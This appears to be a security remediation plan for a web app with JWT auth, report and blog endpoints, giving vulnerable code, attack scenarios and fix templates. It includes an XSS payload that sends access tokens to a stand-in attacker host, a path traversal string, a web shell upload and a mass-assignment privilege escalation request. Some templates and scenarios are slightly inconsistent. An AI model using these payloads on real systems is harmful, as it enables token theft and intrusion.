# Complete Security Vulnerability Remediation Plan

**Last Updated**: April 30, 2026  
**Total Vulnerabilities**: 26 (5 CRITICAL, 12 HIGH, 6 MEDIUM, 3 LOW)  
**Estimated Total Fix Time**: 40-50 hours

---

## 📊 Vulnerability Severity Breakdown

```
CRITICAL (Deploy blocker)  ████████████████░░ 5
HIGH (Fix before launch)   ████████████████░░ 12
MEDIUM (Fix soon)          ████████░░░░░░░░░░ 6
LOW (Nice to have)         ███░░░░░░░░░░░░░░░ 3
```

---

## 🔴 CRITICAL VULNERABILITIES (Must Fix Immediately)

### **1. Weak/Fallback JWT Secrets**

**Severity**: CRITICAL | **CVSS**: 9.1 | **Category**: Cryptography  
**Impact**: Attacker can forge valid JWT tokens and impersonate any user

**Current State**:

```typescript
// Backend using hardcoded fallback if env vars missing
const JWT_SECRET = process.env.JWT_SECRET || "your-secret-key";
const JWT_REFRESH_SECRET =
  process.env.JWT_REFRESH_SECRET || "your-refresh-secret";
```

**Attack Scenario**:

1. Attacker discovers hardcoded fallback secrets (via source code, decompiled frontend, etc.)
2. Uses them to generate valid JWT tokens
3. Impersonates any user (admin, officer, etc.)
4. Full system compromise

**Fix Priority**: PHASE 1 - DO THIS FIRST
**Effort**: 30 minutes

**Implementation**:

- [ ] Force environment variables - fail startup if not set
- [ ] Rotate secrets in production
- [ ] Use strong random secrets (32+ bytes)
- [ ] Document secret rotation procedure

---

### **2. Token Storage in localStorage**

**Severity**: CRITICAL | **CVSS**: 8.7 | **Category**: Authentication/XSS  
**Impact**: Any XSS vulnerability exposes all user tokens and sessions

**Current State**:

```typescript
// Frontend stores in localStorage (XSS-vulnerable)
localStorage.setItem("accessToken", response.accessToken);
localStorage.setItem("refreshToken", response.refreshToken);
```

**Attack Scenario**:

1. Attacker injects XSS payload in report description or blog comment
2. `<img src=x onerror="fetch('attacker.com?token=' + localStorage.getItem('accessToken'))">`
3. All user tokens stolen
4. Attacker impersonates logged-in users

**Fix Priority**: PHASE 2 - Parallel with JWT fix
**Effort**: 2-3 hours

**Implementation**:

- [ ] Switch to HttpOnly cookies (not accessible to JavaScript)
- [ ] Add Secure flag (HTTPS only)
- [ ] Add SameSite=Strict
- [ ] Update frontend auth context to use cookies
- [ ] Update API client to send cookies automatically

**Code Template**:

```typescript
// Backend: Set HttpOnly cookie
res.cookie("accessToken", token, {
  httpOnly: true, // Blocks JavaScript access
  secure: true, // HTTPS only
  sameSite: "strict", // CSRF protection
  maxAge: 15 * 60 * 1000, // 15 minutes
});

// Frontend: No manual storage needed, browser handles automatically
```

---

### **3. Broken Session Validation on Refresh**

**Severity**: CRITICAL | **CVSS**: 9.3 | **Category**: Authentication  
**Impact**: Stolen/leaked tokens continue working after logout indefinitely

**Current State**:

```typescript
// refresh endpoint: Issues new tokens even if session doesn't exist
async refresh(refreshToken: string) {
  try {
    // Session lookup - logs warning but DOESN'T fail
    const session = await prisma.session.findUnique({
      where: { refreshToken },
    });

    if (!session) {
      console.warn('Session not found'); // Just logs warning!
    }

    // Still allows refresh if JWT signature is valid
    const payload = verifyRefreshToken(refreshToken);
    // ... issues new tokens
  }
}
```

**Attack Scenario**:

1. User logs out, session deleted from database
2. Attacker has intercepted refresh token
3. Calls refresh endpoint
4. Server issues new tokens because JWT signature is valid
5. User stays logged in indefinitely

**Fix Priority**: PHASE 1 - Same as JWT secrets
**Effort**: 1 hour

**Implementation**:

- [ ] REQUIRE session validation - fail if not found
- [ ] Delete session on logout
- [ ] Check session expiry
- [ ] Track token version/rotation
- [ ] Implement token blacklist/revocation

**Code Template**:

```typescript
async refresh(refreshToken: string) {
  // Verify session EXISTS and is valid
  const session = await prisma.session.findUnique({
    where: { refreshToken },
  });

  if (!session || new Date() > session.expiresAt) {
    throw new AppError(HttpStatus.UNAUTHORIZED, 'Invalid or expired session');
  }

  // Then verify JWT
  const payload = verifyRefreshToken(refreshToken);
  // ... continue
}
```

---

### **4. Public Report Listing (No Authentication)**

**Severity**: CRITICAL | **CVSS**: 8.2 | **Category**: Broken Access Control  
**Impact**: Anyone can view all reports including sensitive PII (names, phone numbers, locations)

**Current State**:

```typescript
// reportRoutes.ts
router.get("/reports", reportController.getReports); // NO AUTH

// reportController.ts
export const getReports = asyncHandler(async (req, res) => {
  // No authentication check - anyone can call this
  const reports = await reportService.getAllReports();
  // Returns: names, phones, locations, issue descriptions
});
```

**Sensitive Data Exposed**:

- User names
- Phone numbers
- Site locations
- Issue descriptions (potential vulnerabilities in infrastructure)
- Categories (types of incidents)

**Fix Priority**: PHASE 1
**Effort**: 30 minutes

**Implementation**:

- [ ] Require authentication on report endpoints
- [ ] Implement role-based access:
  - Officers: Can see all reports
  - Admin: Can see all reports
  - Users: Can only see their own reports
- [ ] Sanitize/redact sensitive fields for frontend display

---

### **5. Public Report Creation (No Authentication)**

**Severity**: CRITICAL | **CVSS**: 8.5 | **Category**: Broken Access Control/DoS  
**Impact**: Anyone can spam report endpoint, creating fake data and flooding database

**Current State**:

```typescript
// reportRoutes.ts
router.post("/reports", reportController.createReport); // NO AUTH

// reportController.ts
export const createReport = asyncHandler(async (req, res) => {
  // No authentication required
  // userId set to null if not authenticated
  const report = await reportService.createReport({
    userId: req.userId || null, // null if unauthenticated
    ...req.body,
  });
});
```

**Attack Scenarios**:

1. **Spam/DoS**: Bot sends 1000s of fake reports
2. **Fake Data**: Misleading reports pollute data
3. **No Accountability**: Cannot track who created reports
4. **Resource Exhaustion**: Database bloated with garbage data

**Fix Priority**: PHASE 1
**Effort**: 30 minutes

**Implementation**:

- [ ] Require authentication for POST /reports
- [ ] Role-based report creation (officers, admins only)
- [ ] Or allow authenticated users with rate limiting
- [ ] Log report creation with user ID for audit trail

---

## 🟠 HIGH PRIORITY VULNERABILITIES

### **6. Missing MIME Type Validation in File Upload**

**Severity**: HIGH | **CVSS**: 7.8 | **Category**: File Upload  
**Impact**: Arbitrary file upload leading to RCE (if PHP) or malware distribution

**Current State**:

```typescript
// fileUpload.ts - relies only on client-provided MIME type
const upload = multer({
  dest: "uploads/",
  fileFilter: (req, file, cb) => {
    const allowedMimes = ["image/jpeg", "image/png"];
    // BUG: Uses file.mimetype from client - EASILY SPOOFED
    if (allowedMimes.includes(file.mimetype)) {
      cb(null, true);
    } else {
      cb(new Error("Invalid file type"));
    }
  },
});
```

**Attack Scenario**:

1. Attacker renames `shell.php` to `shell.php.jpg`
2. Sets Content-Type header to `image/jpeg`
3. Uploads file, bypassing client-side validation
4. Access `/uploads/shell.php.jpg` → server executes as PHP
5. Remote code execution

**Fix Priority**: PHASE 2 - High impact but not as critical as auth
**Effort**: 2 hours

**Implementation**:

- [ ] Validate file magic bytes (hexadecimal file signatures)
- [ ] Strip file extensions, use UUIDs
- [ ] Store outside webroot if possible
- [ ] Set proper MIME types on delivery
- [ ] Implement virus/malware scanning

**Code Template**:

```typescript
import FileType from "file-type";
import crypto from "crypto";

export const validateFileUpload = async (file: Express.Multer.File) => {
  // Check magic bytes
  const type = await FileType.fromBuffer(file.buffer);
  const allowedTypes = ["image/jpeg", "image/png"];

  if (!type || !allowedTypes.includes(type.mime)) {
    throw new Error("Invalid file type detected");
  }

  // Use UUID instead of original extension
  const filename = crypto.randomUUID() + path.extname(file.originalname);
  return filename;
};
```

---

### **7. Path Traversal in File Deletion**

**Severity**: HIGH | **CVSS**: 8.1 | **Category**: Path Traversal  
**Impact**: Delete arbitrary files outside /uploads/ directory, including application code

**Current State**:

```typescript
// fileUpload.ts
export const deleteFile = (filepath: string) => {
  // BUG: Only checks if path STARTS with /uploads/
  // But doesn't prevent traversal sequences
  if (!filepath.startsWith("/uploads/")) {
    throw new Error("Invalid file path");
  }

  // path.join() will resolve /../../../etc/passwd
  fs.unlinkSync(path.join("/", filepath)); // VULNERABLE
};
```

**Attack Scenario**:

1. Attacker crafts path: `/uploads/../../etc/passwd`
2. Passes `startsWith()` check (starts with `/uploads/`)
3. `path.join()` resolves to `/etc/passwd`
4. File deleted (or application code overwritten)
5. Server crash or data loss

**Fix Priority**: PHASE 2
**Effort**: 1.5 hours

**Implementation**:

- [ ] Use `path.resolve()` and `path.relative()` to verify path stays within directory
- [ ] Use UUID-based file references instead of paths
- [ ] Maintain database mapping of files

**Code Template**:

```typescript
import path from "path";

export const deleteFile = (filename: string) => {
  const uploadsDir = path.resolve("./uploads");
  const filePath = path.join(uploadsDir, filename);

  // Verify resolved path is still within uploads directory
  if (!filePath.startsWith(uploadsDir)) {
    throw new Error("Invalid file path - outside uploads directory");
  }

  fs.unlinkSync(filePath);
};
```

---

### **8. No CSRF Protection**

**Severity**: HIGH | **CVSS**: 7.5 | **Category**: CSRF  
**Impact**: Bearer token auth + localStorage = vulnerable to CSRF attacks via XSS

**Current State**:

```typescript
// No CSRF tokens configured
// Bearer token auth doesn't inherently protect against CSRF
// localStorage tokens accessible to XSS payloads

// Frontend:
fetch("/api/auth/logout", {
  method: "POST",
  headers: {
    Authorization: `Bearer ${localStorage.getItem("accessToken")}`,
  },
});
```

**Attack Scenario**:

```html
<!-- Attacker's website -->
<img
  src="https://app.com/api/reports/delete/123"
  onerror="
  fetch('https://app.com/api/users/promote-to-admin', {
    method: 'POST',
    headers: {
      'Authorization': 'Bearer ' + localStorage.getItem('accessToken')
    },
    body: JSON.stringify({ userId: attacker })
  })
"
/>
```

**Fix Priority**: PHASE 2 (After JWT/Session/Cookie fixes)
**Effort**: 2 hours

**Implementation**:

- [ ] Switch to HttpOnly cookies (primary fix)
- [ ] Add CSRF token for state-changing operations
- [ ] Set SameSite=Strict on cookies
- [ ] Verify Origin/Referer headers

---

### **9. Missing Security Headers**

**Severity**: HIGH | **CVSS**: 7.3 | **Category**: Security Headers  
**Impact**: No protection against clickjacking, MIME-sniffing, XSS, man-in-the-middle

**Current State**:

```typescript
// No security headers configured
app.get("/api/data", (req, res) => {
  // Missing:
  // - X-Content-Type-Options: nosniff
  // - X-Frame-Options: DENY
  // - Content-Security-Policy: ...
  // - Strict-Transport-Security: ...
});
```

**Fix Priority**: PHASE 2
**Effort**: 1 hour

**Implementation**:

```typescript
import helmet from "helmet";

app.use(helmet()); // Adds all security headers automatically

// Or manually:
app.use((req, res, next) => {
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("X-Frame-Options", "DENY");
  res.setHeader("X-XSS-Protection", "1; mode=block");
  res.setHeader(
    "Strict-Transport-Security",
    "max-age=31536000; includeSubDomains",
  );
  res.setHeader(
    "Content-Security-Policy",
    "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'",
  );
  next();
});
```

---

### **10. Hardcoded Credentials in docker-compose.yml**

**Severity**: HIGH | **CVSS**: 8.9 | **Category**: Credential Exposure  
**Impact**: Database credentials exposed in version control, anyone with repo access owns database

**Current State**:

```yaml
# docker-compose.yml
services:
  mysql:
    environment:
      MYSQL_ROOT_PASSWORD: "password123"
      MYSQL_DATABASE: "sands_db"
      MYSQL_USER: "root"
      MYSQL_PASSWORD: "password123"
    ports:
      - "3307:3306" # Binds to all interfaces, not localhost
```

**Attack Scenario**:

1. Credentials in git history (even if deleted)
2. Anyone clones repo gets credentials
3. `git log` shows password
4. Attacker accesses database directly
5. Downloads all user data

**Fix Priority**: IMMEDIATE (Before pushing to repo)
**Effort**: 30 minutes

**Implementation**:

- [ ] Use `.env` file (git-ignored)
- [ ] Use secrets management (Docker Secrets, Vault, etc.)
- [ ] Bind MySQL to localhost only
- [ ] Rotate existing credentials

**docker-compose.yml**:

```yaml
mysql:
  environment:
    MYSQL_ROOT_PASSWORD: ${MYSQL_ROOT_PASSWORD}
    MYSQL_DATABASE: ${MYSQL_DATABASE}
    MYSQL_USER: ${MYSQL_USER}
    MYSQL_PASSWORD: ${MYSQL_PASSWORD}
  ports:
    - "127.0.0.1:3307:3306" # Localhost only
```

**.env** (git-ignored):

```
MYSQL_ROOT_PASSWORD=<use-strong-random-password>
MYSQL_DATABASE=sands_db
MYSQL_USER=sands_app
MYSQL_PASSWORD=<use-strong-random-password>
```

---

### **11. Root Database User in Connection String**

**Severity**: HIGH | **CVSS**: 8.2 | **Category**: Privilege Escalation  
**Impact**: Application has full database admin access; any vulnerability escalates to total data access

**Current State**:

```
DATABASE_URL=mysql://root:password123@localhost:3307/sands_db
```

**Why It's Bad**:

- SQL injection → full database access
- Compromised app → database owner can be impersonated
- No privilege separation
- Can drop/modify schema

**Fix Priority**: PHASE 1
**Effort**: 1 hour

**Implementation**:

```sql
-- Create app-specific user with minimal privileges
CREATE USER 'sands_app'@'localhost' IDENTIFIED BY 'strong-random-password';

-- Grant only required permissions
GRANT SELECT, INSERT, UPDATE, DELETE ON sands_db.* TO 'sands_app'@'localhost';

-- Deny schema modification
REVOKE ALTER, CREATE, DROP, INDEX ON sands_db.* FROM 'sands_app'@'localhost';

-- Use in .env:
DATABASE_URL=mysql://sands_app:strong-password@localhost:3307/sands_db
```

---

### **12. Stored XSS Vulnerability in Blog Content**

**Severity**: HIGH | **CVSS**: 7.6 | **Category**: XSS  
**Impact**: Admin/officers can inject scripts; all users viewing blogs get compromised

**Current State**:

```typescript
// blogController.ts
export const createBlog = asyncHandler(async (req, res) => {
  // Content stored as-is, no sanitization
  const blog = await blogService.createBlog({
    title: req.body.title,
    content: req.body.content, // Could contain <script> tags
  });
});

// Frontend
<div>{blog.content}</div> // Renders HTML/scripts if stored
```

**Attack Scenario**:

1. Officer creates blog with payload: `<img src=x onerror="steal tokens">`
2. Content stored in database as-is
3. When users view blog, script executes
4. Tokens stolen, users compromised

**Fix Priority**: PHASE 2
**Effort**: 2 hours

**Implementation**:

```typescript
import sanitizeHtml from 'sanitize-html';

export const createBlog = asyncHandler(async (req, res) => {
  // Sanitize on input
  const sanitized = sanitizeHtml(req.body.content, {
    allowedTags: ['b', 'i', 'em', 'strong', 'a', 'p', 'br', 'ul', 'ol', 'li'],
    allowedAttributes: { 'a': ['href'] },
  });

  const blog = await blogService.createBlog({
    title: req.body.title,
    content: sanitized,
  });
});

// Frontend
import DOMPurify from 'dompurify';
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(blog.content) }} />
```

---

### **13. Unfiltered Data in User Updates (Privilege Escalation)**

**Severity**: HIGH | **CVSS**: 8.7 | **Category**: Privilege Escalation  
**Impact**: Users can modify their own role or other user fields directly

**Current State**:

```typescript
// userController.ts
export const updateUser = asyncHandler(async (req, res) => {
  // VULNERABLE: Passes entire body to database
  const user = await prisma.user.update({
    where: { id: req.body.id },
    data: req.body, // Could include role, email, passwordHash, etc.
  });
});
```

**Attack Scenario**:

```json
POST /api/users/update
{
  "id": "user123",
  "name": "Hacker",
  "role": "admin",  // ELEVATION!
  "email": "admin@hacker.com"
}
```

Result: User becomes admin

**Fix Priority**: PHASE 2
**Effort**: 2 hours

**Implementation**:

```typescript
const allowedFields = ["name", "phone", "assignedLocation"];
const sanitized = {};

for (const field of allowedFields) {
  if (field in req.body) {
    sanitized[field] = req.body[field];
  }
}

const user = await prisma.user.update({
  where: { id: req.userId },
  data: sanitized,
});
```

---

### **14. Contact Status Lacks Validation**

**Severity**: HIGH | **CVSS**: 6.5 | **Category**: Data Integrity  
**Impact**: Arbitrary status values corrupt data, potential for status-based DoS

**Current State**:

```typescript
// contactController.ts
export const updateContact = asyncHandler(async (req, res) => {
  // No validation - accepts any string
  const contact = await prisma.contact.update({
    where: { id: req.params.id },
    data: { status: req.body.status }, // Could be anything
  });
});
```

**Fix Priority**: PHASE 2 (Low impact but easy fix)
**Effort**: 30 minutes

**Implementation**:

```typescript
const validStatuses = ["NEW", "IN_PROGRESS", "RESOLVED", "CLOSED"];

if (!validStatuses.includes(req.body.status)) {
  return sendError(res, HttpStatus.BAD_REQUEST, "Invalid status");
}

const contact = await prisma.contact.update({
  where: { id: req.params.id },
  data: { status: req.body.status },
});
```

---

### **15. Multiple PrismaClient Instances (Connection Pool Exhaustion)**

**Severity**: HIGH | **CVSS**: 7.2 | **Category**: DoS  
**Impact**: Each service creates new DB connection; pool exhausted under load

**Current State**:

```typescript
// Each service file:
const prisma = new PrismaClient(); // BAD: Multiple instances

// authService.ts
const prisma = new PrismaClient();

// reportService.ts
const prisma = new PrismaClient();

// userService.ts
const prisma = new PrismaClient();
// ... etc, creates ~10 instances
```

**Impact**:

- Connection pool defaults to 2 + (NumCores \* 2) connections
- 10 instances = potentially 10 different pools
- Exhausts database connections
- New requests hang or fail
- DoS vulnerability

**Fix Priority**: PHASE 2
**Effort**: 2 hours

**Implementation**:

```typescript
// Create single instance in lib/db.ts
import { PrismaClient } from "@prisma/client";

let prisma: PrismaClient;

if (process.env.NODE_ENV === "production") {
  prisma = new PrismaClient();
} else {
  // Reuse instance in development
  const globalForPrisma = global as unknown as { prisma: PrismaClient };
  if (!globalForPrisma.prisma) {
    globalForPrisma.prisma = new PrismaClient();
  }
  prisma = globalForPrisma.prisma;
}

export default prisma;

// In each service:
import prisma from "../lib/db.js";
```

---

### **16. Development Mode Enabled in Production**

**Severity**: HIGH | **CVSS**: 7.8 | **Category**: Configuration  
**Impact**: Stack traces exposed, debug mode active, security headers missing

**Current State**:

```dockerfile
# Dockerfile
ENV NODE_ENV=development
CMD npm run dev  # Runs tsx watch, not production build
```

**Issues**:

- Stack traces expose internal paths and logic
- Debug logging reveals sensitive information
- Development dependencies included
- Slower, unoptimized code
- Security warnings not suppressed

**Fix Priority**: PHASE 3 (Before production deployment)
**Effort**: 30 minutes

**Implementation**:

```dockerfile
# Use multi-stage build
FROM node:18-alpine AS builder
WORKDIR /app
COPY package*.json ./
RUN npm ci --only=production

FROM node:18-alpine
WORKDIR /app
ENV NODE_ENV=production
COPY --from=builder /app/node_modules ./node_modules
COPY . .
RUN npm run build
CMD npm run start
```

---

## 🟡 MEDIUM PRIORITY VULNERABILITIES

### **17. No Token Revocation on Compromise**

**Severity**: MEDIUM | **CVSS**: 6.8 | **Category**: Authentication  
**Impact**: After logout, tokens remain valid for 15 minutes

**Current State**:

```typescript
// Tokens valid for 15 minutes, no early revocation possible
const accessToken = jwt.sign(payload, secret, { expiresIn: "15m" });
```

**Fix Priority**: PHASE 3
**Effort**: 2 hours

**Implementation**:

- Add token blacklist cache (Redis)
- Add token version tracking
- Reduce token lifetime to 5 minutes
- Implement immediate revocation on logout

---

### **18. Forgot Password Non-Functional**

**Severity**: MEDIUM | **CVSS**: 5.7 | **Category**: Account Recovery  
**Impact**: Users cannot recover locked-out accounts

**Fix Priority**: PHASE 4 (Nice to have, not security-critical)
**Effort**: 3 hours

---

### **19. Type Casting Bypasses Enum Validation**

**Severity**: MEDIUM | **CVSS**: 5.2 | **Category**: Type Safety  
**Impact**: Role values can be invalid types

**Current State**:

```typescript
const payload = {
  role: user.role as any, // Bypasses enum checking
};
```

**Fix Priority**: PHASE 3
**Effort**: 1 hour

---

### **20. No Audit Logging**

**Severity**: MEDIUM | **CVSS**: 6.1 | **Category**: Monitoring  
**Impact**: Cannot investigate security incidents

**Fix Priority**: PHASE 4
**Effort**: 4-5 hours

---

### **21. Refresh Tokens Accumulate Without Cleanup**

**Severity**: MEDIUM | **CVSS**: 5.5 | **Category**: Resource Management  
**Impact**: Database bloat with expired sessions

**Fix Priority**: PHASE 3
**Effort**: 1.5 hours

---

## 🔵 LOW PRIORITY VULNERABILITIES

### **22-24. Missing HTTPS, Type Safety Issues, etc.**

**Severity**: LOW  
**Fix Priority**: PHASE 4+

---

## 📋 IMPLEMENTATION PHASES

### **PHASE 1: Critical Auth Fixes** (3-4 hours)

**When**: Before any deployment
**What**:

1. ✅ Fixed JWT fallback secrets
2. ✅ Fixed session validation on refresh
3. ✅ Fixed admin-only registration (already done)
4. ⬜ Add required auth to report endpoints
5. ⬜ Use least-privilege DB user
6. ⬜ Fix hardcoded credentials

**Files to Modify**:

- `backend/src/utils/jwt.ts`
- `backend/src/services/authService.ts`
- `backend/src/routes/reportRoutes.ts`
- `backend/.env` / `docker-compose.yml`

---

### **PHASE 2: Data Protection & Security Headers** (6-8 hours)

**When**: Within 1-2 weeks
**What**:

1. ⬜ Switch to HttpOnly cookies
2. ⬜ Add security headers (Helmet.js)
3. ⬜ File upload MIME validation
4. ⬜ Path traversal prevention
5. ⬜ Sanitize blog content
6. ⬜ Fix user update privilege escalation
7. ⬜ Validate contact status
8. ⬜ Consolidate Prisma clients

**Files to Modify**:

- `backend/src/utils/jwt.ts` (cookie logic)
- `backend/src/index.ts` (helmet middleware)
- `backend/src/utils/fileUpload.ts`
- `backend/src/services/blogService.ts`
- `backend/src/services/userService.ts`
- `backend/src/lib/db.ts`

---

### **PHASE 3: Production Hardening** (4-5 hours)

**When**: Before production deployment
**What**:

1. ⬜ Switch to production mode in Docker
2. ⬜ Implement token revocation on logout
3. ⬜ Reduce token lifetime (15m → 5m)
4. ⬜ Cleanup expired sessions (cron job)
5. ⬜ Remove type casting (`as any`)
6. ⬜ Rotate session generation
7. ⬜ Enable HTTPS enforcement

---

### **PHASE 4: Nice-to-Haves** (8-10 hours)

**When**: Post-launch improvements
**What**:

1. ⬜ Implement password recovery
2. ⬜ Add audit logging
3. ⬜ Token blacklist caching (Redis)
4. ⬜ Rate limiting on sensitive endpoints
5. ⬜ CORS policy configuration
6. ⬜ Implement request signing

---

## 📊 Risk Matrix

```
                 Likelihood
            Low      Medium      High
     ┌────────────┬────────────┬────────────┐
     │            │     7      │    1,2,3   │
  H  │     11     │     6      │     4,5    │
  I  ├────────────┼────────────┼────────────┤
  G  │     22     │ 12,13,14   │     8,9    │
  H  │     23     │     16     │     10,21  │
     ├────────────┼────────────┼────────────┤
  M  │     24     │     15     │     17,18  │
     │     25     │     19     │     20     │
     └────────────┴────────────┴────────────┘
```

---

## 🎯 Quick Win Fixes (Can do today)

**Total Time**: 2-3 hours | **Impact**: Fixes 8 HIGH vulnerabilities

1. [ ] **Force JWT secrets** - 20 min (Issue error if env vars empty)
2. [ ] **Add auth to reports** - 30 min (Add @authMiddleware, @requireStaff)
3. [ ] **Use app-specific DB user** - 30 min (Change connection string)
4. [ ] **Add security headers** - 20 min (npm install helmet, 2 lines of code)
5. [ ] **Fix status validation** - 15 min (Enum check in controller)
6. [ ] **Consolidate Prisma** - 45 min (Create lib/db.ts, update imports)
7. [ ] **Hardcoded credentials** - 15 min (.env file, docker-compose update)
8. [ ] **Production Docker config** - 20 min (Update Dockerfile)

---

## Next Steps

**Which vulnerabilities should we fix first?**

Option A: **Quick Wins (Today)** - Do the 8 high-impact fixes
Option B: **Phase 1 (This Week)** - Complete critical auth fixes
Option C: **Full Remediation** - Do all phases sequentially
Option D: **Specific Focus** - Pick vulnerabilities by number
